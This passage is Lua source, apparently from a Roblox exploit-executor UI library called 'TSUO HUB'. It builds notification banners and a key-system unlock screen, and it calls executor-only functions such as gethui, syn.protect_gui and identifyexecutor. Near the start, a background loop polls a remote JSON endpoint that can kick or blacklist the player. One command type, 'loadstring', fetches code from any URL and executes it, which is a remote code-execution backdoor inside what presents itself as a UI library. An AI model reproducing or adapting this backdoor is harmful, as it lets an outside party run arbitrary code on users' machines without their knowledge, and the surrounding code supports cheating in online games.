								AutomaticSize = Enum.AutomaticSize.Y,
								AnchorPoint = Vector2.new(0.5, 0),
								Position = UDim2.new(0.5, 0, 0, 16),
								BackgroundColor3 = t3.panel
							}
						end
					end

					t52.BorderSizePixel = 0

					local v917 = v914(s12, t52, ScreenGui2)

					v40(v917, 12)
					v41(v917, t3.accent, 0.4, 1.4)
					v42(v917, 12, 12, 16, 16)
					v35("TextLabel", {
						Size = UDim2.new(1, 0, 0, 0),
						AutomaticSize = Enum.AutomaticSize.Y,
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansMedium,
						TextSize = 13,
						TextColor3 = t3.txt,
						TextWrapped = true,
						TextXAlignment = Enum.TextXAlignment.Left,
						Text = p220 or "UI disabled."
					}, v917)
					task.delay(8, function()
						pcall(function()
							ScreenGui2:Destroy()
						end)
					end)
				end)
			end
			local function v918(p221, p222, p223)
				if u896 then
					pcall(function()
						u896:Destroy()
					end)
					u896 = nil
				end

				local Frame23 = v35("Frame", {
					Size = UDim2.fromOffset(420, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					AnchorPoint = Vector2.new(0.5, 0),
					Position = UDim2.new(0.5, 0, 0, 14),
					BackgroundColor3 = t3.panel,
					BorderSizePixel = 0,
					ZIndex = 500
				}, ScreenGui)

				v40(Frame23, 12)
				v41(Frame23, t3.accent, 0.4, 1.4)
				v42(Frame23, 10, 10, 16, 16)
				v35("UIListLayout", {
					Padding = UDim.new(0, 2),
					SortOrder = Enum.SortOrder.LayoutOrder
				}, Frame23)

				if p221 and p221 ~= "" then
					v35("TextLabel", {
						Size = UDim2.new(1, 0, 0, 18),
						BackgroundTransparency = 1,
						LayoutOrder = 1,
						Font = Enum.Font.BuilderSansExtraBold,
						TextSize = 14,
						TextColor3 = t3.txt,
						TextXAlignment = Enum.TextXAlignment.Left,
						Text = p221,
						ZIndex = 501
					}, Frame23)
				end

				v35("TextLabel", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					LayoutOrder = 2,
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 12,
					TextColor3 = t3.dim,
					TextWrapped = true,
					TextXAlignment = Enum.TextXAlignment.Left,
					Text = p222 or "",
					ZIndex = 501
				}, Frame23)
				u896 = Frame23

				if not p223 then
					task.delay(10, function()
						if u896 == Frame23 then
							pcall(function()
								Frame23:Destroy()
							end)
							u896 = nil
						end
					end)
				end
			end
			local function v920(p224)
				local v921 = tostring(LocalPlayer.UserId)

				if type(p224.blacklist) == "table" then
					for _, v in ipairs(p224.blacklist) do
						if tostring(v) ~= v921 then
							continue
						end

						pcall(function()
							local v924 = LocalPlayer
							local Kick = LocalPlayer.Kick
							local message = p224.message ~= "" and p224.message

							Kick(v924, message or "Access revoked")
						end)

						return
					end

					if p224.enabled == false then
						v912(p224.message)

						return
					end

					if type(p224.minVersion) == "string" and p224.minVersion ~= "" and v905(v887, p224.minVersion) then
						local v927 = v912
						local message = p224.message ~= "" and p224.message or "Update the UI (min " .. p224.minVersion .. ")"

						v927(message)

						return
					end
				else
					if p224.enabled == false then
						v912(p224.message)

						return
					end

					if type(p224.minVersion) == "string" and p224.minVersion ~= "" and v905(v887, p224.minVersion) then
						v912(p224.message ~= "" and p224.message or "Update the UI (min " .. p224.minVersion .. ")")

						return
					end
				end

				if p224.maintenance == true and not u897 then
					u897 = true

					local v929 = obj
					local Notify = obj.Notify
					local t53 = {
						Title = "Maintenance"
					}
					local message = p224.message ~= "" and p224.message

					t53.Content = message or "UI under maintenance."
					t53.Kind = "warning"
					t53.Duration = 8
					Notify(v929, t53)
				end

				if p224.cmdId and p224.cmdId ~= "" and p224.cmdId ~= cmdId then
					cmdId = p224.cmdId

					if v901(p224) and v898(p224) then
						local cmdKind = p224.cmdKind

						if cmdKind == "kick" then
							pcall(function()
								LocalPlayer:Kick(p224.cmdText ~= "" and p224.cmdText or "Ended")
							end)
						elseif cmdKind == "notify" then
							obj:Notify({
								Title = p224.cmdTitle ~= "" and p224.cmdTitle or "Notice",
								Content = p224.cmdText,
								Image = p224.cmdImage ~= "" and p224.cmdImage or nil,
								Kind = "info",
								Duration = 10
							})
						elseif cmdKind == "banner" then
							v918(p224.cmdTitle, p224.cmdText, p224.cmdPersist == true)
						elseif cmdKind == "loadstring" then
							u895 = true
							pcall(function()
								obj:Destroy()
							end)

							local v934 = tostring(p224.cmdText or "")

							task.spawn(function()
								pcall(function()
									local v935 = v934

									if v935:match("^%s*https?://") then
										local game_ = game
										local v937 = game_
										local HttpGet = game_.HttpGet
										local v939 = v935:gsub("^%s+", "")

										v935 = HttpGet(v937, v939)
									end

									local chunk = loadstring(v935)

									if chunk then
										chunk()
									end
								end)
							end)
						end
					end
				end
			end

			task.spawn(function()
				local v941 = true

				while not u895 and ScreenGui.Parent do
					local v942 = v941 and v891 or url

					v941 = false

					local ok, result = pcall(function()
						return game:HttpGet(v942)
					end)

					if ok and type(result) == "string" then
						local ok2, result2 = pcall(function()
							return HttpService:JSONDecode(result)
						end)

						if ok2 and type(result2) == "table" then
							pcall(v920, result2)
						end
					end

					task.wait(v889)
				end
			end)
		end
	end

	return obj
end
t7.CreateKeySystem = function(p225, p226)
	local v947 = p226 or {}

	if v947.Theme and t2[v947.Theme] then
		for k, v in pairs(t2[v947.Theme]) do
			t3[k] = v
		end
	end

	if v947.Accent then
		t3.accent = v947.Accent
		t3.accent2 = v947.Accent:Lerp(Color3.new(0, 0, 0), 0.28)
	end

	if t7._activeKeySG then
		pcall(function()
			t7._activeKeySG:Destroy()
		end)
	end

	local t54 = {}
	local ScreenGui = v35("ScreenGui", {
		Name = v23(),
		ResetOnSpawn = false,
		IgnoreGuiInset = true,
		DisplayOrder = 1000000,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	})
	local v952 = false

	if type(gethui) == "function" then
		v952 = pcall(function()
			ScreenGui.Parent = gethui()
		end)
	end

	if not v952 and type(syn) == "table" and syn.protect_gui then
		v952 = pcall(function()
			syn.protect_gui(ScreenGui)
			ScreenGui.Parent = v4("CoreGui")
		end)
	end

	if not (v952 or pcall(function()
		ScreenGui.Parent = v4("CoreGui")
	end)) then
		ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
	end

	t7._activeKeySG = ScreenGui

	local n26 = 316
	local Frame = v35("Frame", {
		Size = UDim2.fromOffset(400, 316),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundTransparency = 1,
		Active = true
	}, ScreenGui)
	local UIScale = v35("UIScale", {
		Scale = 0
	}, Frame)

	v35("ImageLabel", {
		Image = "rbxassetid://6015897843",
		ScaleType = Enum.ScaleType.Slice,
		SliceCenter = Rect.new(49, 49, 450, 450),
		ImageColor3 = Color3.new(0, 0, 0),
		ImageTransparency = 0.62,
		BackgroundTransparency = 1,
		Size = UDim2.new(1, 44, 1, 44),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 8),
		ZIndex = 0
	}, Frame)

	local Frame2 = v35("Frame", {
		Size = UDim2.new(1, 0, 1, 0),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = 0.06,
		BorderSizePixel = 0,
		ClipsDescendants = true,
		Active = true,
		ZIndex = 1
	}, Frame)
	local u957 = false
	local vector2 = Vector2.zero
	local vector22 = Vector2.zero

	table.insert(t54, Frame2.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			u957 = true
			vector2 = Vector2.new(input.Position.X, input.Position.Y)
			vector22 = Vector2.new(Frame.Position.X.Offset, Frame.Position.Y.Offset)
		end
	end))
	table.insert(t54, UserInputService.InputChanged:Connect(function(input)
		if not u957 then
			return
		end

		if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		local v960 = Vector2.new(input.Position.X, input.Position.Y) - vector2

		Frame.Position = UDim2.new(0.5, vector22.X + v960.X, 0.5, vector22.Y + v960.Y)
	end))
	table.insert(t54, UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u957 = false
		elseif input.UserInputType == Enum.UserInputType.Touch then
			u957 = false

			return
		end
	end))
	v40(Frame2, 18)
	v35("UIGradient", {
		Rotation = 115,
		Color = ColorSequence.new(t3.panelTop, t3.panel)
	}, Frame2)

	local v961 = v41(Frame2, Color3.new(1, 1, 1), 0.45, 1.5)
	local UIGradient = v35("UIGradient", {
		Rotation = 90,
		Color = ColorSequence.new(t3.accent, t3.accent2),
		Transparency = NumberSequence.new(0, 0.45)
	}, v961)

	v47(UIScale, 0.42, {
		Scale = 1
	}, Enum.EasingStyle.Back)

	local t55 = {}

	local function v964(p227, p228)
		p227.x = math.random(14, 386)
		p227.y = p228 and math.random(0, 316) or 324
		p227.sp = 8 + math.random() * 14
		p227.sw = 4 + math.random() * 9
		p227.ph = math.random() * math.pi * 2
		p227.tr = 0.72 + math.random() * 0.16

		local v965 = math.random(2, 5)

		p227.img.Size = UDim2.fromOffset(v965, v965)
	end

	for i = 1, 10 do
		local t56 = {
			img = v35("ImageLabel", {
				Image = "rbxassetid://266543268",
				BackgroundTransparency = 1,
				ImageColor3 = t3.accent,
				ImageTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Size = UDim2.fromOffset(4, 4),
				ZIndex = 1
			}, Frame2)
		}

		v964(t56, true)
		t55[i] = t56
	end

	local n27 = 0
	local n28 = 0
	local n29 = 0.033333333333333333

	table.insert(t54, RunService.Heartbeat:Connect(function(i)
		n28 += i

		if n28 < n29 then
			return
		end

		i = n28
		n28 = 0
		n27 += i
		UIGradient.Rotation = (n27 * 45) % 360

		local D, H, q = t3.accent:ToHSV()
		local Q = math.sin(n27 * 1.5) * 0.05

		UIGradient.Color = ColorSequence.new(Color3.fromHSV((D + Q) % 1, H, q), Color3.fromHSV((D - 0.06 + Q) % 1, math.min(H + 0.15, 1), q * 0.8))

		for D, D in ipairs(t55) do
			D.y -= D.sp * i

			if D.y < -8.0 then
				v964(D)
			end

			local i = 0

			if D.y > n26 - 44 then
				i = (D.y - (n26 - 44)) / 52
			elseif D.y < 44 then
				i = (44 - D.y) / 52
			end

			D.img.ImageColor3 = t3.accent
			D.img.ImageTransparency = math.clamp(D.tr + i * (1 - D.tr), 0, 1)
			D.img.Position = UDim2.fromOffset(math.floor(D.x + math.sin(n27 * 0.8 + D.ph) * D.sw), math.floor(D.y))
		end
	end))

	local Frame3 = v35("Frame", {
		Size = UDim2.new(0, 60, 2, 0),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(-0.2, 0, 0.5, 0),
		Rotation = 18,
		BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame2)

	v35("UIGradient", {
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 1),
			NumberSequenceKeypoint.new(0.5, 0.9),
			NumberSequenceKeypoint.new(1, 1)
		})
	}, Frame3)
	task.delay(0.25, function()
		v47(Frame3, 0.7, {
			Position = UDim2.new(1.2, 0, 0.5, 0)
		}, Enum.EasingStyle.Quart)
		task.delay(0.75, function()
			pcall(function()
				Frame3:Destroy()
			end)
		end)
	end)

	local Frame4 = v35("Frame", {
		Size = UDim2.fromOffset(46, 46),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromOffset(43, 43),
		BackgroundTransparency = 1,
		ZIndex = 2
	}, Frame2)

	v35("UICorner", {
		CornerRadius = UDim.new(0, 12)
	}, Frame4)

	local v980 = v41(Frame4, t3.accent, 0.4, 1.5)

	task.spawn(function()
		while Frame4.Parent do
			Frame4.Size = UDim2.fromOffset(46, 46)
			v980.Transparency = 0.4
			v47(Frame4, 1.6, {
				Size = UDim2.fromOffset(70, 70)
			}, Enum.EasingStyle.Quad)
			v47(v980, 1.6, {
				Transparency = 1
			})
			task.wait(1.7)
		end
	end)

	local Frame5 = v35("Frame", {
		Size = UDim2.fromOffset(46, 46),
		Position = UDim2.fromOffset(20, 20),
		BackgroundColor3 = t3.accent2,
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame2)

	v40(Frame5, 12)
	v35("UIGradient", {
		Rotation = 55,
		Color = ColorSequence.new(t3.accent, t3.accent2)
	}, Frame5)
	v41(Frame5, t3.accent, 0.1, 1.5)
	v40(v35("ImageLabel", {
		Size = UDim2.new(1, -6, 1, -6),
		Position = UDim2.fromOffset(3, 3),
		BackgroundTransparency = 1,
		Image = v947.Logo or "rbxassetid://10734897102",
		ScaleType = Enum.ScaleType.Crop,
		ZIndex = 4
	}, Frame5), 10)

	local UIScale2 = v35("UIScale", {
		Scale = 0
	}, Frame5)

	task.delay(0.16, function()
		v47(UIScale2, 0.4, {
			Scale = 1
		}, Enum.EasingStyle.Back)
	end)
	v35("TextLabel", {
		Size = UDim2.fromOffset(280, 22),
		Position = UDim2.fromOffset(78, 22),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansExtraBold,
		TextSize = 19,
		TextColor3 = t3.txt,
		TextXAlignment = Enum.TextXAlignment.Left,
		Text = v947.Title or "TSUO HUB",
		ZIndex = 2
	}, Frame2)
	v35("TextLabel", {
		Size = UDim2.fromOffset(280, 16),
		Position = UDim2.fromOffset(78, 44),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansMedium,
		TextSize = 12,
		TextColor3 = t3.dim,
		TextXAlignment = Enum.TextXAlignment.Left,
		Text = v947.SubTitle or "key system",
		ZIndex = 2
	}, Frame2)

	local s13 = "unknown"

	pcall(function()
		if type(identifyexecutor) == "function" then
			local tostring_ = tostring
			local v985 = identifyexecutor()

			s13 = tostring_(v985)
		end
	end)

	local Frame6 = v35("Frame", {
		Size = UDim2.new(1, -40, 0, 48),
		Position = UDim2.fromOffset(20, 80),
		BackgroundColor3 = t3.hole,
		BackgroundTransparency = 0.3,
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame2)

	v40(Frame6, 11)
	v41(Frame6, t3.line, 0.94, 1)

	local ImageLabel = v35("ImageLabel", {
		Size = UDim2.fromOffset(34, 34),
		Position = UDim2.fromOffset(8, 7),
		BackgroundColor3 = t3.accent2,
		BorderSizePixel = 0,
		Image = "rbxthumb://type=AvatarHeadShot&id=" .. tostring(LocalPlayer.UserId) .. "&w=60&h=60",
		ZIndex = 3
	}, Frame6)

	v40(ImageLabel, 10)
	v41(ImageLabel, t3.accent, 0.3, 1.5)
	v35("TextLabel", {
		Size = UDim2.new(1, -130, 0, 15),
		Position = UDim2.fromOffset(50, 8),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansBold,
		TextSize = 13,
		TextColor3 = t3.txt,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Text = LocalPlayer.DisplayName or LocalPlayer.Name,
		ZIndex = 3
	}, Frame6)
	v35("TextLabel", {
		Size = UDim2.new(1, -130, 0, 13),
		Position = UDim2.fromOffset(50, 25),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansMedium,
		TextSize = 11,
		TextColor3 = t3.dim,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Text = "@" .. LocalPlayer.Name,
		ZIndex = 3
	}, Frame6)

	local Frame7 = v35("Frame", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(1, -10, 0.5, 0),
		BackgroundColor3 = t3.accent2,
		BackgroundTransparency = 0.72,
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame6)

	v40(Frame7, 8)
	v35("ImageLabel", {
		Size = UDim2.fromOffset(13, 13),
		Position = UDim2.fromOffset(9, 4),
		BackgroundTransparency = 1,
		Image = t1.wrench,
		ImageColor3 = t3.lav,
		ZIndex = 4
	}, Frame7)
	v35("TextLabel", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		Position = UDim2.fromOffset(26, 0),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansBold,
		TextSize = 11,
		TextColor3 = t3.lav,
		Text = s13,
		ZIndex = 4
	}, Frame7)
	v35("UIPadding", {
		PaddingRight = UDim.new(0, 10)
	}, Frame7)

	local Frame8 = v35("Frame", {
		Size = UDim2.new(1, -40, 0, 42),
		Position = UDim2.fromOffset(20, 138),
		BackgroundColor3 = t3.hole,
		BackgroundTransparency = 0.25,
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame2)

	v40(Frame8, 11)

	local v990 = v41(Frame8, t3.line, 1, 1.2)
	local ImageLabel2 = v35("ImageLabel", {
		Size = UDim2.fromOffset(17, 17),
		Position = UDim2.fromOffset(14, 12),
		BackgroundTransparency = 1,
		Image = t1.key,
		ImageColor3 = t3.dim,
		ZIndex = 3
	}, Frame8)
	local TextBox = v35("TextBox", {
		Size = UDim2.new(1, -48, 1, 0),
		Position = UDim2.fromOffset(40, 0),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansMedium,
		TextSize = 14,
		TextColor3 = t3.txt,
		PlaceholderText = v947.Placeholder or "paste your key here...",
		PlaceholderColor3 = t3.dim,
		Text = "",
		ClearTextOnFocus = false,
		TextXAlignment = Enum.TextXAlignment.Left,
		ZIndex = 3
	}, Frame8)

	table.insert(t54, TextBox.Focused:Connect(function()
		v47(v990, 0.15, {
			Color = t3.accent,
			Transparency = 0.15,
			Thickness = 1.5
		})
		v47(ImageLabel2, 0.15, {
			ImageColor3 = t3.accent
		})
	end))
	table.insert(t54, TextBox.FocusLost:Connect(function()
		v47(v990, 0.2, {
			Color = t3.line,
			Transparency = 1,
			Thickness = 1.2
		})
		v47(ImageLabel2, 0.2, {
			ImageColor3 = t3.dim
		})
	end))

	local TextButton = v35("TextButton", {
		Size = UDim2.new(1, -40, 0, 42),
		Position = UDim2.fromOffset(20, 190),
		BackgroundColor3 = t3.accent2,
		AutoButtonColor = false,
		Font = Enum.Font.BuilderSansExtraBold,
		TextSize = 15,
		TextColor3 = Color3.new(1, 1, 1),
		Text = "Unlock",
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame2)

	v40(TextButton, 12)
	v35("UIGradient", {
		Rotation = 90,
		Color = ColorSequence.new(t3.accent, t3.accent2)
	}, TextButton)
	v68(TextButton)

	local ImageLabel3 = v35("ImageLabel", {
		Size = UDim2.fromOffset(18, 18),
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0, 18, 0.5, 0),
		BackgroundTransparency = 1,
		Image = t1.key,
		ImageColor3 = Color3.new(1, 1, 1),
		ZIndex = 3
	}, TextButton)

	v51(TextButton, 12)
	v58(TextButton, 0.97)

	local Frame9 = v35("Frame", {
		Size = UDim2.fromOffset(0, 18),
		AutomaticSize = Enum.AutomaticSize.X,
		Position = UDim2.fromOffset(20, 242),
		BackgroundTransparency = 1,
		ZIndex = 2
	}, Frame2)

	v35("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		Padding = UDim.new(0, 7),
		VerticalAlignment = Enum.VerticalAlignment.Center
	}, Frame9)

	local Frame10 = v35("Frame", {
		Size = UDim2.fromOffset(7, 7),
		BackgroundColor3 = t3.accent,
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame9)

	v40(Frame10, 4)

	local TextLabel = v35("TextLabel", {
		Size = UDim2.fromOffset(0, 18),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansMedium,
		TextSize = 12,
		TextColor3 = t3.dim,
		Text = "paste your key and unlock",
		ZIndex = 2
	}, Frame9)

	local function v998(p229, p230)
		TextLabel.Text = p229

		local dim = p230 or t3.dim

		TextLabel.TextColor3 = dim
		Frame10.BackgroundColor3 = dim == t3.dim and t3.accent or dim
	end

	local Frame11 = v35("Frame", {
		Size = UDim2.new(1, -40, 0, 32),
		Position = UDim2.fromOffset(20, 270),
		BackgroundTransparency = 1,
		ZIndex = 2
	}, Frame2)

	v35("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		Padding = UDim.new(0, 8),
		HorizontalAlignment = Enum.HorizontalAlignment.Right
	}, Frame11)

	local function v1001(p231, p232, p233)
		local TextButton2 = v35("TextButton", {
			Size = UDim2.fromOffset(0, 32),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = t3.pillBg,
			BackgroundTransparency = 0.35,
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			ZIndex = 2
		}, Frame11)

		v40(TextButton2, 9)

		local v1003 = v41(TextButton2, t3.accent, t3.bAccent, 1)

		v51(TextButton2, 9)
		v58(TextButton2, 0.95)

		local Frame12 = v35("Frame", {
			Size = UDim2.fromOffset(0, 32),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			ZIndex = 3
		}, TextButton2)

		v35("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			Padding = UDim.new(0, 7),
			VerticalAlignment = Enum.VerticalAlignment.Center
		}, Frame12)
		v35("UIPadding", {
			PaddingLeft = UDim.new(0, 12),
			PaddingRight = UDim.new(0, 12)
		}, Frame12)
		v35("ImageLabel", {
			Size = UDim2.fromOffset(15, 15),
			BackgroundTransparency = 1,
			Image = t1[p232] or t1.key,
			ImageColor3 = t3.lav,
			LayoutOrder = 1,
			ZIndex = 3
		}, Frame12)
		v35("TextLabel", {
			Size = UDim2.fromOffset(0, 32),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			Font = Enum.Font.BuilderSansBold,
			TextSize = 12,
			TextColor3 = t3.lav,
			Text = p231,
			LayoutOrder = 2,
			ZIndex = 3
		}, Frame12)
		TextButton2.MouseEnter:Connect(function()
			v47(v1003, 0.12, {
				Transparency = 0.3
			})
		end)
		TextButton2.MouseLeave:Connect(function()
			v47(v1003, 0.15, {
				Transparency = t3.bAccent
			})
		end)
		TextButton2.MouseButton1Click:Connect(p233)

		return TextButton2
	end
	local function v1005()
		if v947.GetKeyUrl and type(setclipboard) == "function" then
			setclipboard(v947.GetKeyUrl)
			v998("link copied — get your key", t3.accent)
		end
	end

	if v947.GetKeyUrl then
		v1001("Get Key", "key", v1005)
	end

	if v947.DiscordUrl then
		v1001("Discord", "globe", function()
			if type(setclipboard) == "function" then
				setclipboard(v947.DiscordUrl)
			end

			v998("Discord invite copied", t3.accent)
		end)
	end

	local function v1006(p234)
		for _, v in ipairs(t54) do
			pcall(function()
				v:Disconnect()
			end)
		end

		v47(UIScale, 0.3, {
			Scale = 0
		}, Enum.EasingStyle.Quart, Enum.EasingDirection.In)
		task.delay(0.32, function()
			pcall(function()
				ScreenGui:Destroy()
			end)

			if t7._activeKeySG == ScreenGui then
				t7._activeKeySG = nil
			end

			if p234 then
				pcall(p234)
			end
		end)
	end

	local u1009 = false
	local u1010 = false

	local function v1011()
		if u1010 then
			return
		end

		u1010 = true

		local color3 = Color3.fromRGB(80, 220, 130)

		v998("valid key — entering", color3)
		TextButton.Text = "Unlocked"
		v47(TextButton, 0.3, {
			BackgroundColor3 = color3
		})
		v47(ImageLabel3, 0.3, {
			ImageColor3 = Color3.new(1, 1, 1)
		})

		if v947.SavePath and type(writefile) == "function" then
			pcall(function()
				writefile(v947.SavePath, TextBox.Text)
			end)
		end

		task.delay(0.5, function()
			v1006(v947.OnSuccess)
		end)
	end
	local function v1013(p235)
		v998(p235 or "invalid key", Color3.fromRGB(255, 80, 96))
		v54(Frame8)
		v47(v990, 0.1, {
			Color = Color3.fromRGB(255, 80, 96),
			Transparency = 0.2,
			Thickness = 1.6
		})
		task.delay(0.8, function()
			if not u1010 then
				v47(v990, 0.3, {
					Color = t3.line,
					Transparency = 1,
					Thickness = 1.2
				})
			end
		end)
	end
	local function v1014(p236)
		if u1009 or u1010 then
			return
		end

		local Text = p236 or TextBox.Text

		if Text == "" then
			v1013("Paste a key first.")

			return
		end

		u1009 = true
		v998("Checking...", t3.accent)
		TextButton.Text = "..."

		local function v1016(p237, p238)
			u1009 = false
			TextButton.Text = "Unlock"

			if p237 then
				v1011()
			else
				v1013(p238)
			end
		end

		local Validate = v947.Validate

		if type(Validate) ~= "function" then
			v1016(true)

			return
		end

		local v1018 = v947.Async == true

		if not v1018 then
			local ok, result = pcall(function()
				return debug and debug.info and debug.info(Validate, "a")
			end)

			if ok and type(result) == "number" and result >= 2 then
				v1018 = true
			end
		end

		local function v1021(p239)
			local v1022 = p239
			local v1023 = tostring(v1022 or "?"):gsub("^.-:%d+:%s*", "")

			if #v1023 > 90 then
				v1023 = v1023:sub(1, 90) .. "..."
			end

			return v1023
		end

		if v1018 then
			task.spawn(function()
				local ok, result = pcall(Validate, Text, v1016)

				if not (ok or u1010) then
					warn("[TSUO KEY] Validate falhou: " .. tostring(result))
					v1016(false, "Validation error: " .. v1021(result))
				end
			end)
		else
			task.spawn(function()
				local ok, result, result2 = pcall(Validate, Text)

				if ok then
					local v1029 = v1016
					local v1030 = result and true

					v1029(v1030 or false, result2)
				else
					warn("[TSUO KEY] Validate falhou: " .. tostring(result))
					v1016(false, "Validation error: " .. v1021(result))
				end
			end)
		end
	end

	table.insert(t54, TextButton.MouseButton1Click:Connect(function()
		v1014()
	end))
	table.insert(t54, TextBox.FocusLost:Connect(function(enterPressed)
		if enterPressed then
			v1014()
		end
	end))

	if v947.SavePath and type(isfile) == "function" and type(readfile) == "function" then
		pcall(function()
			if isfile(v947.SavePath) then
				local v1031 = readfile(v947.SavePath)

				if v1031 and v1031 ~= "" then
					TextBox.Text = v1031
					task.defer(function()
						v1014(v1031)
					end)
				end
			end
		end)
	end

	return {
		Close = function()
			v1006()
		end,
		SetStatus = v998,
		Verify = function()
			v1014()
		end
	}
end

return t7